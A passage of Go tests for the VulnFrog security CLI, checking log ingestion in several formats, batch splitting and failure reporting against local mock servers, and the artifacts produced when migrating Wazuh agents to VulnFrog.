		_, _ = io.WriteString(w, `{"valid":true,"format":"sigma","rule_count":1,"rules":[{"id":"r1","title":"t","severity":"high","source":"logs","condition":{"field":"actor","op":"eq","value":"root"}}],"diagnostics":[{"severity":"warning","code":"w","detail":"d"}],"errors":[]}`)
	}))
	t.Cleanup(srv.Close)
	client := newHubClient(srv.URL, "api-key", nil)
	res, err := client.ValidateRules(context.Background(), ValidateRulesRequest{Format: "sigma", Content: "raw-content"})
	if err != nil {
		t.Fatalf("ValidateRules: %v", err)
	}
	if !res.Valid || res.RuleCount != 1 || len(res.Rules) != 1 || len(res.Diagnostics) != 1 || len(res.Errors) != 0 {
		t.Fatalf("unexpected response: %+v", res)
	}
	mu.Lock()
	rawBody, gotMethod, gotPath, gotAuth := body, method, path, auth
	mu.Unlock()
	if gotMethod != http.MethodPost || gotPath != "/api/v1/rules/validate" || gotAuth != "Bearer api-key" {
		t.Fatalf("captured method=%q path=%q auth=%q", gotMethod, gotPath, gotAuth)
	}
	var req ValidateRulesRequest
	if err := json.Unmarshal(rawBody, &req); err != nil {
		t.Fatalf("decode request: %v", err)
	}
	if req.Format != "sigma" || req.Content != "raw-content" {
		t.Fatalf("unexpected request: %+v", req)
	}
}

type dimIngestCapture struct {
	mu        sync.Mutex
	requests  []IngestLogsRequest
	bodySizes []int
	calls     int
	failAt    int
}

func newDimIngestServer(t *testing.T, failAt int) (*httptest.Server, *dimIngestCapture) {
	t.Helper()
	cap := &dimIngestCapture{failAt: failAt}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPost || r.URL.Path != "/api/v1/ingest/logs" {
			http.NotFound(w, r)
			return
		}
		raw, err := io.ReadAll(r.Body)
		if err != nil {
			http.Error(w, "read body", http.StatusBadRequest)
			return
		}
		var req IngestLogsRequest
		if err := json.Unmarshal(raw, &req); err != nil {
			http.Error(w, "bad json", http.StatusBadRequest)
			return
		}
		cap.mu.Lock()
		callIdx := cap.calls
		cap.calls++
		cap.requests = append(cap.requests, req)
		cap.bodySizes = append(cap.bodySizes, len(raw))
		fail := cap.failAt >= 0 && callIdx == cap.failAt
		cap.mu.Unlock()
		if fail {
			w.WriteHeader(http.StatusInternalServerError)
			_, _ = io.WriteString(w, `{"error":"injected backend failure"}`)
			return
		}
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(IngestLogsResponse{
			Format:   req.Format,
			Accepted: len(req.Events),
			Parsed:   len(req.Events),
		})
	}))
	t.Cleanup(srv.Close)
	return srv, cap
}

func (c *dimIngestCapture) snapshot() ([]IngestLogsRequest, []int) {
	c.mu.Lock()
	defer c.mu.Unlock()
	reqs := append([]IngestLogsRequest(nil), c.requests...)
	sizes := append([]int(nil), c.bodySizes...)
	return reqs, sizes
}

func TestCLIIngestDryRunFormats(t *testing.T) {
	h := newDIMHarness(t)
	dir := t.TempDir()
	cases := []struct {
		format   string
		content  string
		expected int
	}{
		{"syslog", "<163>1 2024-03-04T05:06:07Z host1 app1 1234 ID47 - hello world\n", 1},
		{"cef", "CEF:0|V|P|1|S|N|8|src=10.1.2.3 shost=web01 suser=alice sproc=sshd msg=hello\n", 1},
		{"leef", "LEEF:1.0|Vendor|Prod|1.0|E1|src=1.1.1.1\tmsg=tab msg\tuser=bob\n", 1},
		{"json", "{\"message\":\"m1\",\"source\":\"app\"}\n{\"message\":\"m2\",\"source\":\"app\"}\n", 2},
		{"otlp", `{"resourceLogs":[{"scopeLogs":[{"logRecords":[{"timeUnixNano":"1700000000123456789","severityNumber":17,"body":{"stringValue":"otlp body"}}]}]}]}`, 1},
	}
	for _, tc := range cases {
		t.Run(tc.format, func(t *testing.T) {
			path := filepath.Join(dir, "input."+tc.format)
			dimWriteFile(t, path, []byte(tc.content), 0o600)
			code, out, errOut := h.run("ingest", "--format", tc.format, "--input", path, "--dry-run", "--json")
			if code != 0 {
				t.Fatalf("dry run %s code=%d err=%q out=%q", tc.format, code, errOut, out)
			}
			requireValidJSON(t, out)
			var res struct {
				Format             string   `json:"format"`
				DryRun             bool     `json:"dry_run"`
				Parsed             int      `json:"parsed"`
				ParseErrors        int      `json:"parse_errors"`
				Warnings           []string `json:"warnings"`
				BatchesSucceeded   int      `json:"batches_succeeded"`
				EventsAcknowledged int      `json:"events_acknowledged"`
			}
			if err := json.Unmarshal([]byte(out), &res); err != nil {
				t.Fatalf("decode dry run %s: %v", tc.format, err)
			}
			if res.Format != tc.format || !res.DryRun || res.Parsed != tc.expected || res.ParseErrors != 0 || res.BatchesSucceeded != 0 || res.EventsAcknowledged != 0 {
				t.Fatalf("unexpected dry run %s result: %+v", tc.format, res)
			}
		})
	}

	code, out, errOut := h.runStdin("{\"message\":\"m1\",\"source\":\"app\"}\n{\"message\":\"m2\",\"source\":\"app\"}\n", "ingest", "--format", "json", "--input", "-", "--dry-run", "--json")
	if code != 0 {
		t.Fatalf("stdin dry run code=%d err=%q out=%q", code, errOut, out)
	}
	var stdinRes struct {
		Parsed int  `json:"parsed"`
		DryRun bool `json:"dry_run"`
	}
	if err := json.Unmarshal([]byte(out), &stdinRes); err != nil || stdinRes.Parsed != 2 || !stdinRes.DryRun {
		t.Fatalf("stdin result=%+v err=%v out=%q", stdinRes, err, out)
	}

	code, out, _ = h.runStdin("{\"message\":\"m1\",\"source\":\"app\"}\n{\"message\":\"m2\",\"source\":\"app\"}\n", "ingest", "--format", "json", "--input", "-", "--dry-run")
	if code != 0 || !strings.Contains(out, "dry_run: true") || !strings.Contains(out, "parsed: 2") {
		t.Fatalf("human dry run code=%d out=%q", code, out)
	}

	if code, _, _ := h.run("ingest", "--format", "bogus", "--input", "-", "--dry-run"); code != 2 {
		t.Fatalf("bogus format code=%d want 2", code)
	}
	if code, _, _ := h.run("ingest", "--format", "json", "--input", dir, "--dry-run"); code != 2 {
		t.Fatalf("directory raw format code=%d want 2", code)
	}
	if code, _, _ := h.run("ingest", "--format", "json", "--input", "-", "--dry-run", "--source", "audit"); code != 1 {
		t.Fatalf("reserved source code=%d want 1", code)
	}
}

func datadogTestLine(id, msg, extra string) string {
	if extra == "" {
		return fmt.Sprintf(`{"id":%q,"timestamp":"2024-01-02T03:04:05Z","host":"h1","source":"app","severity":"info","message":%q}`+"\n", id, msg)
	}
	return fmt.Sprintf(`{"id":%q,"timestamp":"2024-01-02T03:04:05Z","host":"h1","source":"app","severity":"info","message":%q,"extra":%q}`+"\n", id, msg, extra)
}

func TestCLIIngestDatadogDryRunAndLive(t *testing.T) {
	h := newDIMHarness(t)
	dir := filepath.Join(t.TempDir(), "archive")
	dimWriteFile(t, filepath.Join(dir, "a.jsonl"), []byte(datadogTestLine("1", "one", "keep")+datadogTestLine("2", "two", "")), 0o600)
	gz := dimGzip(t, []byte(datadogTestLine("2", "two", "")+datadogTestLine("3", "three", "")))
	gzPath := filepath.Join(dir, "b.json.gz")
	dimWriteFile(t, gzPath, gz, 0o600)

	code, out, errOut := h.run("ingest", "--format", "datadog-s3", "--input", dir, "--dry-run", "--json")
	if code != 0 {
		t.Fatalf("datadog dry run code=%d err=%q out=%q", code, errOut, out)
	}
	requireValidJSON(t, out)
	var dry struct {
		Format            string `json:"format"`
		DryRun            bool   `json:"dry_run"`
		Parsed            int    `json:"parsed"`
		ParseErrors       int    `json:"parse_errors"`
		FilesScanned      int    `json:"files_scanned"`
		FilesFailed       int    `json:"files_failed"`
		CompressedBytes   int64  `json:"compressed_bytes"`
		DecompressedBytes int64  `json:"decompressed_bytes"`
		LinesRead         int    `json:"lines_read"`
		EventsParsed      int    `json:"events_parsed"`
		EventsEmitted     int    `json:"events_emitted"`
		DuplicatesSkipped int    `json:"duplicates_skipped"`
	}
	if err := json.Unmarshal([]byte(out), &dry); err != nil {
		t.Fatalf("decode datadog dry run: %v", err)
	}
	if dry.Format != "datadog-s3" || !dry.DryRun || dry.Parsed != 4 || dry.ParseErrors != 0 ||
		dry.FilesScanned != 2 || dry.FilesFailed != 0 || dry.CompressedBytes <= 0 || dry.DecompressedBytes <= 0 ||
		dry.LinesRead != 4 || dry.EventsParsed != 4 || dry.EventsEmitted != 0 || dry.DuplicatesSkipped != 1 {
		t.Fatalf("unexpected datadog dry run: %+v", dry)
	}

	code, out, errOut = h.run("ingest", "--format", "datadog-s3", "--input", gzPath, "--dry-run", "--json")
	if code != 0 {
		t.Fatalf("datadog file dry run code=%d err=%q out=%q", code, errOut, out)
	}
	var fileDry struct {
		Parsed       int `json:"parsed"`
		FilesScanned int `json:"files_scanned"`
	}
	if err := json.Unmarshal([]byte(out), &fileDry); err != nil || fileDry.Parsed != 2 || fileDry.FilesScanned != 1 {
		t.Fatalf("datadog file dry run=%+v err=%v out=%q", fileDry, err, out)
	}

	srv, cap := newDimIngestServer(t, -1)
	t.Setenv("VULNFROG_URL", srv.URL)
	t.Setenv("VULNFROG_API_KEY", "test-key")
	code, out, errOut = h.run("ingest", "--format", "datadog-s3", "--input", dir, "--host", "hst_1", "--hostname", "host1", "--source", "datadog-live", "--json")
	if code != 0 {
		t.Fatalf("datadog live code=%d err=%q out=%q", code, errOut, out)
	}
	requireValidJSON(t, out)
	var live struct {
		Parsed             int  `json:"parsed"`
		DryRun             bool `json:"dry_run"`
		BatchesSucceeded   int  `json:"batches_succeeded"`
		EventsAcknowledged int  `json:"events_acknowledged"`
		EventsEmitted      int  `json:"events_emitted"`
	}
	if err := json.Unmarshal([]byte(out), &live); err != nil {
		t.Fatalf("decode datadog live: %v", err)
	}
	if live.Parsed != 4 || live.DryRun || live.BatchesSucceeded < 1 || live.EventsAcknowledged != 3 || live.EventsEmitted != 3 {
		t.Fatalf("unexpected datadog live result: %+v", live)
	}
	reqs, _ := cap.snapshot()
	if len(reqs) == 0 {
		t.Fatal("expected canonical ingest requests")
	}
	totalEvents := 0
	foundExtra := false
	for _, req := range reqs {
		if req.Format != "canonical" || req.HostID != "hst_1" || req.Hostname != "host1" || req.Source != "datadog-live" {
			t.Fatalf("unexpected canonical request metadata: format=%q host=%q hostname=%q source=%q", req.Format, req.HostID, req.Hostname, req.Source)
		}
		totalEvents += len(req.Events)
		for _, ev := range req.Events {
			if ev.Fields["extra"] == "keep" {
				foundExtra = true
			}
		}
	}
	if totalEvents != 3 || !foundExtra {
		t.Fatalf("datadog live events total=%d extra=%t", totalEvents, foundExtra)
	}
}

func TestCLIIngestLiveBatchingAndPartialFailure(t *testing.T) {
	h := newDIMHarness(t)
	dir := t.TempDir()
	var lines strings.Builder
	for i := 0; i < 1200; i++ {
		fmt.Fprintf(&lines, `{"message":"event-%d","source":"app","custom_field":"keep-%d"}`+"\n", i, i)
	}
	countPath := filepath.Join(dir, "count.jsonl")
	dimWriteFile(t, countPath, []byte(lines.String()), 0o600)

	srv, cap := newDimIngestServer(t, -1)
	t.Setenv("VULNFROG_URL", srv.URL)
	t.Setenv("VULNFROG_API_KEY", "test-key")
	code, out, errOut := h.run("ingest", "--format", "json", "--input", countPath, "--host", "hst_batch", "--hostname", "batch-host", "--source", "custom-src", "--json")
	if code != 0 {
		t.Fatalf("count batching code=%d err=%q out=%q", code, errOut, out)
	}
	requireValidJSON(t, out)
	var res struct {
		Format             string `json:"format"`
		DryRun             bool   `json:"dry_run"`
		Parsed             int    `json:"parsed"`
		BatchesSucceeded   int    `json:"batches_succeeded"`
		EventsAcknowledged int    `json:"events_acknowledged"`
		FailedBatchIndex   *int   `json:"failed_batch_index"`
		FailedBatchStatus  string `json:"failed_batch_status"`
	}
	if err := json.Unmarshal([]byte(out), &res); err != nil {
		t.Fatalf("decode count batching: %v", err)
	}
	if res.Format != "json" || res.DryRun || res.Parsed != 1200 || res.BatchesSucceeded != 3 || res.EventsAcknowledged != 1200 || res.FailedBatchIndex != nil || res.FailedBatchStatus != "" {
		t.Fatalf("unexpected count batching result: %+v", res)
	}
	reqs, sizes := cap.snapshot()
	if len(reqs) != 3 {
		t.Fatalf("expected 3 batches, got %d", len(reqs))
	}
	counts := []int{len(reqs[0].Events), len(reqs[1].Events), len(reqs[2].Events)}
	if counts[0] != 500 || counts[1] != 500 || counts[2] != 200 {
		t.Fatalf("unexpected batch counts: %v", counts)
	}
	seenFields := 0
	for i, req := range reqs {
		if sizes[i] > ingestCLIBatchBytes {
			t.Fatalf("batch %d body size %d exceeds limit %d", i, sizes[i], ingestCLIBatchBytes)
		}
		if req.Format != "canonical" || req.HostID != "hst_batch" || req.Hostname != "batch-host" || req.Source != "custom-src" {
			t.Fatalf("batch %d unexpected metadata: %+v", i, req)
		}
		for _, ev := range req.Events {
			if strings.HasPrefix(ev.Fields["custom_field"], "keep-") {
				seenFields++
			}
		}
	}
	if seenFields != 1200 {
		t.Fatalf("lossless fields preserved for %d of 1200 events", seenFields)
	}

	var sizeLines strings.Builder
	bigVal := strings.Repeat("x", 480)
	for i := 0; i < 400; i++ {
		var b strings.Builder
		fmt.Fprintf(&b, `{"message":"sized-%d","source":"app"`, i)
		for j := 0; j < 10; j++ {
			fmt.Fprintf(&b, `,"f%d":"%s"`, j, bigVal)
		}
		b.WriteString("}\n")
		sizeLines.WriteString(b.String())
	}
	sizePath := filepath.Join(dir, "size.jsonl")
	dimWriteFile(t, sizePath, []byte(sizeLines.String()), 0o600)

	srvSize, capSize := newDimIngestServer(t, -1)
	t.Setenv("VULNFROG_URL", srvSize.URL)
	t.Setenv("VULNFROG_API_KEY", "test-key")
	code, out, errOut = h.run("ingest", "--format", "json", "--input", sizePath, "--json")
	if code != 0 {
		t.Fatalf("size batching code=%d err=%q out=%q", code, errOut, out)
	}
	if err := json.Unmarshal([]byte(out), &res); err != nil {
		t.Fatalf("decode size batching: %v", err)
	}
	if res.Parsed != 400 || res.EventsAcknowledged != 400 || res.BatchesSucceeded < 2 {
		t.Fatalf("unexpected size batching result: %+v", res)
	}
	sizeReqs, sizeBodies := capSize.snapshot()
	if len(sizeReqs) != res.BatchesSucceeded || len(sizeReqs) < 2 {
		t.Fatalf("expected size-split batches, got requests=%d result=%+v", len(sizeReqs), res)
	}
	totalSized := 0
	for i, req := range sizeReqs {
		if len(req.Events) > ingestCLIBatchEvents {
			t.Fatalf("batch %d exceeds event count: %d", i, len(req.Events))
		}
		if sizeBodies[i] > ingestCLIBatchBytes {
			t.Fatalf("batch %d body size %d exceeds limit %d", i, sizeBodies[i], ingestCLIBatchBytes)
		}
		totalSized += len(req.Events)
		if len(req.Events) == 0 || req.Events[0].Fields["f0"] != bigVal {
			t.Fatalf("batch %d lost canonical fields", i)
		}
	}
	if totalSized != 400 {
		t.Fatalf("size-split total events=%d want 400", totalSized)
	}

	if _, err := splitCanonicalBatches([]models.SecurityLogEvent{{Message: strings.Repeat("x", ingestCLIBatchBytes+1024)}}, "h", "n", "s"); err == nil || !strings.Contains(err.Error(), "exceeds") {
		t.Fatalf("oversized single event error=%v", err)
	}

	srvFail, capFail := newDimIngestServer(t, 2)
	t.Setenv("VULNFROG_URL", srvFail.URL)
	t.Setenv("VULNFROG_API_KEY", "test-key")
	code, out, errOut = h.run("ingest", "--format", "json", "--input", countPath, "--json")
	if code == 0 {
		t.Fatalf("mid-stream failure expected non-zero exit, out=%q", out)
	}
	requireValidJSON(t, out)
	if !strings.Contains(errOut, "ingest failed") {
		t.Fatalf("stderr missing failure context: %q", errOut)
	}
	var failRes struct {
		DryRun             bool   `json:"dry_run"`
		Parsed             int    `json:"parsed"`
		BatchesSucceeded   int    `json:"batches_succeeded"`
		EventsAcknowledged int    `json:"events_acknowledged"`
		FailedBatchIndex   *int   `json:"failed_batch_index"`
		FailedBatchStatus  string `json:"failed_batch_status"`
	}
	if err := json.Unmarshal([]byte(out), &failRes); err != nil {
		t.Fatalf("decode partial failure output: %v", err)
	}
	if failRes.DryRun || failRes.Parsed != 1200 || failRes.BatchesSucceeded != 2 || failRes.EventsAcknowledged != 1000 ||
		failRes.FailedBatchIndex == nil || *failRes.FailedBatchIndex != 2 || failRes.FailedBatchStatus != "indeterminate" {
		t.Fatalf("unexpected partial failure result: %+v out=%s", failRes, out)
	}
	failReqs, _ := capFail.snapshot()
	if len(failReqs) != 3 {
		t.Fatalf("expected stop after failed batch, got %d requests", len(failReqs))
	}
}

func TestCLIMigrateWazuhOffline(t *testing.T) {
	h := newDIMHarness(t)
	dir := t.TempDir()
	exportPath := filepath.Join(dir, "agents.json")
	export := `[
  {"id":"000","name":"manager","ip":"10.0.0.1","status":"active","os":{"name":"Ubuntu","platform":"ubuntu","arch":"amd64"}},
  {"id":"001","name":"web-1","ip":"10.0.0.10","status":"active","groups":["web","prod"],"os":{"name":"Ubuntu","platform":"ubuntu","version":"24.04","arch":"amd64"}},
  {"id":"002","name":"win-1","ip":"10.0.0.20","status":"active","os":{"name":"Windows","platform":"windows","arch":"amd64"}}
]`
	dimWriteFile(t, exportPath, []byte(export), 0o600)
	outDir := filepath.Join(t.TempDir(), "artifacts")

	code, out, errOut := h.run("migrate", "wazuh", "--export-file", exportPath, "--out-dir", outDir, "--server-url", "https://vulnfrog.example.com", "--ssh-user", "ops", "--ssh-port", "2222", "--json")
	if code != 0 {
		t.Fatalf("offline migrate code=%d err=%q out=%q", code, errOut, out)
	}
	requireValidJSON(t, out)
	var res struct {
		Coverage         wazuh.CoverageSummary  `json:"coverage"`
		Parity           []wazuh.ParityItem     `json:"parity"`
		SupportedHosts   []wazuh.ClassifiedHost `json:"supported_hosts"`
		UnsupportedHosts []wazuh.ClassifiedHost `json:"unsupported_hosts"`
		OutDir           string                 `json:"out_dir"`
		Artifacts        []string               `json:"artifacts"`
	}
	if err := json.Unmarshal([]byte(out), &res); err != nil {
		t.Fatalf("decode migrate output: %v", err)
	}
	if res.Coverage.TotalAgents != 3 || res.Coverage.SkippedManager != 1 || res.Coverage.SupportedLinux != 1 ||
		res.Coverage.LinuxReady != 1 || res.Coverage.UnsupportedWindows != 1 {
		t.Fatalf("unexpected coverage: %+v", res.Coverage)
	}
	if len(res.Parity) != 10 || len(res.SupportedHosts) != 1 || len(res.UnsupportedHosts) != 1 {
		t.Fatalf("unexpected plan hosts/parity: parity=%d supported=%d unsupported=%d", len(res.Parity), len(res.SupportedHosts), len(res.UnsupportedHosts))
	}
	if res.OutDir != filepath.Clean(outDir) || len(res.Artifacts) != 4 {
		t.Fatalf("unexpected artifacts metadata: out_dir=%q artifacts=%+v", res.OutDir, res.Artifacts)
	}
	expectedModes := map[string]os.FileMode{
		"parity-report.json":  0o600,
		"parity-report.md":    0o600,
		"inventory.ini":       0o600,
		"rollout-parallel.sh": 0o700,
	}
	contents := map[string]string{}
	for name, mode := range expectedModes {
		path := filepath.Join(outDir, name)
		info, err := os.Stat(path)
		if err != nil {
			t.Fatalf("stat %s: %v", name, err)
		}
		if info.Mode().Perm() != mode {
			t.Fatalf("%s mode=%o want %o", name, info.Mode().Perm(), mode)
		}
		raw, err := os.ReadFile(path)
		if err != nil {
			t.Fatalf("read %s: %v", name, err)
		}
		contents[name] = string(raw)
	}
	if !json.Valid([]byte(contents["parity-report.json"])) {
		t.Fatalf("parity-report.json is invalid JSON")
	}
	if !strings.Contains(contents["parity-report.md"], "# VulnFrog Wazuh Migration Plan") || !strings.Contains(contents["parity-report.md"], "## Feature parity") {
		t.Fatalf("parity-report.md missing sections")
	}
	if !strings.Contains(contents["inventory.ini"], "[linux_hosts]") || !strings.Contains(contents["inventory.ini"], `hostname="web-1"`) {
		t.Fatalf("inventory.ini missing host: %s", contents["inventory.ini"])
	}
	if !strings.Contains(contents["rollout-parallel.sh"], "#!/bin/sh") || !strings.Contains(contents["rollout-parallel.sh"], "'https://vulnfrog.example.com'") ||
		!strings.Contains(contents["rollout-parallel.sh"], "'ops@10.0.0.10'") || !strings.Contains(contents["rollout-parallel.sh"], "--ssh-port 2222") {
		t.Fatalf("rollout-parallel.sh missing expected content: %s", contents["rollout-parallel.sh"])
	}
	if strings.Contains(strings.ToLower(contents["rollout-parallel.sh"]), "systemctl stop wazuh") {
		t.Fatalf("rollout script must not stop wazuh")
	}

	code, out, errOut = h.run("--json", "migrate", "wazuh", "--export-file", exportPath)
	if code != 0 {
		t.Fatalf("leading global json migrate code=%d err=%q out=%q", code, errOut, out)
	}
	requireValidJSON(t, out)

	outDirHuman := filepath.Join(t.TempDir(), "human-artifacts")
	code, out, errOut = h.run("migrate", "wazuh", "--export-file", exportPath, "--out-dir", outDirHuman)
	if code != 0 {
		t.Fatalf("human migrate code=%d err=%q out=%q", code, errOut, out)
	}
	for _, want := range []string{"Coverage:", "Feature parity:", "Artifacts:", filepath.Join(outDirHuman, "parity-report.json"), "web-1"} {
		if !strings.Contains(out, want) {
			t.Fatalf("human migrate output missing %q:\n%s", want, out)
		}
	}

	code, _, errOut = h.run("migrate", "wazuh", "--url", "https://127.0.0.1:1", "--user", "admin", "--export-file", exportPath)
	if code != 2 || !strings.Contains(errOut, "cannot combine") {
		t.Fatalf("mixed mode code=%d err=%q", code, errOut)
	}
}

func TestCLIMigrateWazuhHumanTableCellWidthsBounded(t *testing.T) {
	h := newDIMHarness(t)
	dir := t.TempDir()
	exportPath := filepath.Join(dir, "agents-long-name.json")
	longName := strings.Repeat("h", 16<<10)
	export := fmt.Sprintf(`[{"id":"001","name":%q,"ip":"10.0.0.10","status":"active","os":{"name":"Ubuntu","platform":"ubuntu","version":"24.04","arch":"amd64"}}]`, longName)
	dimWriteFile(t, exportPath, []byte(export), 0o600)

	code, out, errOut := h.run("migrate", "wazuh", "--export-file", exportPath)
	if code != 0 {
		t.Fatalf("long hostname migrate code=%d err=%q", code, errOut)
	}
	if len(out) >= 16<<10 {
		t.Fatalf("human table output %d bytes exceeds bound for 16 KiB hostname", len(out))
	}
	wantCell := strings.Repeat("h", 64) + "..."
	if !strings.Contains(out, wantCell) {
		t.Fatalf("expected truncated hostname cell %q in output:\n%s", wantCell, out)
	}
	if strings.Contains(out, strings.Repeat("h", 65)) {
		t.Fatalf("unbounded hostname leaked into human table output")
	}

	code, jsonOut, errOut := h.run("migrate", "wazuh", "--export-file", exportPath, "--json")
	if code != 0 {
		t.Fatalf("long hostname json migrate code=%d err=%q", code, errOut)
	}
	if !strings.Contains(jsonOut, longName) {
		t.Fatalf("json output lost full hostname")
	}
}

func TestCLIMigrateWazuhOfflineTruncatedExport(t *testing.T) {
	h := newDIMHarness(t)
	dir := t.TempDir()
	exportPath := filepath.Join(dir, "agents-partial.json")
	export := `{"error":0,"data":{"affected_items":[
  {"id":"001","name":"web-1","ip":"10.0.0.10","status":"active","os":{"name":"Ubuntu","platform":"ubuntu","version":"24.04","arch":"amd64"}},
  {"id":"002","name":"web-2","ip":"10.0.0.11","status":"active","os":{"name":"Ubuntu","platform":"ubuntu","version":"24.04","arch":"amd64"}}
],"total_affected_items":5,"total_failed_items":1}}`
	dimWriteFile(t, exportPath, []byte(export), 0o600)
	outDir := filepath.Join(t.TempDir(), "artifacts")

	code, out, errOut := h.run("migrate", "wazuh", "--export-file", exportPath, "--out-dir", outDir, "--json")
	if code != 0 {
		t.Fatalf("truncated offline migrate code=%d err=%q out=%q", code, errOut, out)
	}
	requireValidJSON(t, out)
	var res struct {
		Truncated bool                  `json:"truncated"`
		Warnings  []string              `json:"warnings"`
		Coverage  wazuh.CoverageSummary `json:"coverage"`
	}
	if err := json.Unmarshal([]byte(out), &res); err != nil {
		t.Fatalf("decode truncated migrate output: %v", err)
	}
	if !res.Truncated || res.Coverage.TotalAgents != 2 {
		t.Fatalf("truncated export result = %+v", res)
	}
	joined := strings.Join(res.Warnings, " ")
	if !strings.Contains(joined, "partial") || !strings.Contains(joined, "failed") {
		t.Fatalf("truncated export warnings = %v", res.Warnings)
	}
	md, err := os.ReadFile(filepath.Join(outDir, "parity-report.md"))
	if err != nil {
		t.Fatalf("read parity report markdown: %v", err)
	}
	if !strings.Contains(string(md), "source agent list was truncated") || !strings.Contains(string(md), "## Warnings") {
		t.Fatalf("truncated export markdown missing warnings: %s", md)
	}
}

func TestCLIIngestAcceptedMismatchIsIndeterminateFailure(t *testing.T) {
	h := newDIMHarness(t)
	dir := t.TempDir()
	inputPath := filepath.Join(dir, "events.jsonl")
	dimWriteFile(t, inputPath, []byte(`{"message":"one","source":"app"}`+"\n"+`{"message":"two","source":"app"}`+"\n"), 0o600)

	cases := []struct {
		name        string
		accepted    int
		wantErrText string
	}{
		{name: "short", accepted: 1, wantErrText: "server accepted 1 of 2 events"},
		{name: "over", accepted: 5, wantErrText: "server accepted 5 of 2 events"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			var mu sync.Mutex
			calls := 0
			srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				raw, _ := io.ReadAll(r.Body)
				var req IngestLogsRequest
				if err := json.Unmarshal(raw, &req); err != nil {
					http.Error(w, "bad json", http.StatusBadRequest)
					return
				}
				mu.Lock()
				calls++
				mu.Unlock()
				w.Header().Set("Content-Type", "application/json")
				_ = json.NewEncoder(w).Encode(IngestLogsResponse{
					Format:   req.Format,
					Accepted: tc.accepted,
					Parsed:   len(req.Events),
				})
			}))
			t.Cleanup(srv.Close)
			t.Setenv("VULNFROG_URL", srv.URL)
			t.Setenv("VULNFROG_API_KEY", "test-key")
			code, out, errOut := h.run("ingest", "--format", "json", "--input", inputPath, "--json")
			if code != 1 {
				t.Fatalf("mismatch ingest code=%d want 1 err=%q out=%q", code, errOut, out)
			}
			if !strings.Contains(errOut, tc.wantErrText) {
				t.Fatalf("mismatch stderr = %q want %q", errOut, tc.wantErrText)
			}
			requireValidJSON(t, out)
			var res struct {
				Parsed             int    `json:"parsed"`
				BatchesSucceeded   int    `json:"batches_succeeded"`
				EventsAcknowledged int    `json:"events_acknowledged"`
				FailedBatchIndex   *int   `json:"failed_batch_index"`
				FailedBatchStatus  string `json:"failed_batch_status"`
			}
			if err := json.Unmarshal([]byte(out), &res); err != nil {
				t.Fatalf("decode mismatch output: %v", err)
			}
			if res.Parsed != 2 || res.BatchesSucceeded != 0 || res.EventsAcknowledged != 0 ||
				res.FailedBatchIndex == nil || *res.FailedBatchIndex != 0 || res.FailedBatchStatus != "indeterminate" {
				t.Fatalf("unexpected mismatch result: %+v out=%s", res, out)
			}
			mu.Lock()
			gotCalls := calls
			mu.Unlock()
			if gotCalls != 1 {
				t.Fatalf("expected single batch attempt, got %d", gotCalls)
			}
		})
	}
}

func TestCLIIngestSecondBatchAcceptedMismatch(t *testing.T) {
	h := newDIMHarness(t)
	dir := t.TempDir()
	var lines strings.Builder
	for i := 0; i < 501; i++ {
		fmt.Fprintf(&lines, `{"message":"event-%d","source":"app"}`+"\n", i)
	}
	inputPath := filepath.Join(dir, "events.jsonl")
	dimWriteFile(t, inputPath, []byte(lines.String()), 0o600)

	var mu sync.Mutex
	calls := 0
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		raw, _ := io.ReadAll(r.Body)
		var req IngestLogsRequest
		if err := json.Unmarshal(raw, &req); err != nil {
			http.Error(w, "bad json", http.StatusBadRequest)
			return
		}
		mu.Lock()
		callIdx := calls
		calls++
		mu.Unlock()
		accepted := len(req.Events)
		if callIdx == 1 {
			accepted = 0
		}
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(IngestLogsResponse{
			Format:   req.Format,
			Accepted: accepted,
			Parsed:   len(req.Events),
		})
	}))
	t.Cleanup(srv.Close)
	t.Setenv("VULNFROG_URL", srv.URL)
	t.Setenv("VULNFROG_API_KEY", "test-key")
	code, out, errOut := h.run("ingest", "--format", "json", "--input", inputPath, "--json")
	if code != 1 {
		t.Fatalf("second batch mismatch code=%d want 1 err=%q out=%q", code, errOut, out)
	}
	requireValidJSON(t, out)
	var res struct {
		Parsed             int    `json:"parsed"`
		BatchesSucceeded   int    `json:"batches_succeeded"`
		EventsAcknowledged int    `json:"events_acknowledged"`
		FailedBatchIndex   *int   `json:"failed_batch_index"`
		FailedBatchStatus  string `json:"failed_batch_status"`
	}
	if err := json.Unmarshal([]byte(out), &res); err != nil {
		t.Fatalf("decode second batch mismatch output: %v", err)
	}
	if res.Parsed != 501 || res.BatchesSucceeded != 1 || res.EventsAcknowledged != 500 ||
		res.FailedBatchIndex == nil || *res.FailedBatchIndex != 1 || res.FailedBatchStatus != "indeterminate" {
		t.Fatalf("unexpected second batch mismatch result: %+v out=%s", res, out)
	}
	if !strings.Contains(errOut, "server accepted 0 of 1 events") {
		t.Fatalf("second batch mismatch stderr = %q", errOut)
	}
}

func TestCLIMigrateWazuhOnlineTLS(t *testing.T) {
	h := newDIMHarness(t)
	dir := t.TempDir()
	password := "wazuh-super-secret-password"
	t.Setenv("WAZUH_TEST_PASSWORD", password)

	var mu sync.Mutex
	authCalls, agentCalls := 0, 0
	authOK := false
	srv := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		switch r.URL.Path {
		case "/security/user/authenticate":
			user, pass, ok := r.BasicAuth()
			mu.Lock()
			authCalls++
			if r.Method == http.MethodPost && ok && user == "admin" && pass == password {
				authOK = true
			}
			mu.Unlock()
			_, _ = io.WriteString(w, `{"error":0,"data":{"token":"jwt-test-token"}}`)
		case "/agents":
			mu.Lock()
			agentCalls++
			mu.Unlock()
			if r.Header.Get("Authorization") != "Bearer jwt-test-token" {
				http.Error(w, "bad token", http.StatusUnauthorized)
				return
			}
			_, _ = io.WriteString(w, `{"error":0,"data":{"affected_items":[{"id":"001","name":"web-1","ip":"10.0.0.10","status":"active","groups":["web"],"os":{"name":"Ubuntu","platform":"ubuntu","version":"24.04","arch":"amd64"}}],"total_affected_items":1,"total_failed_items":0}}`)
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(srv.Close)
	cert := srv.Certificate()
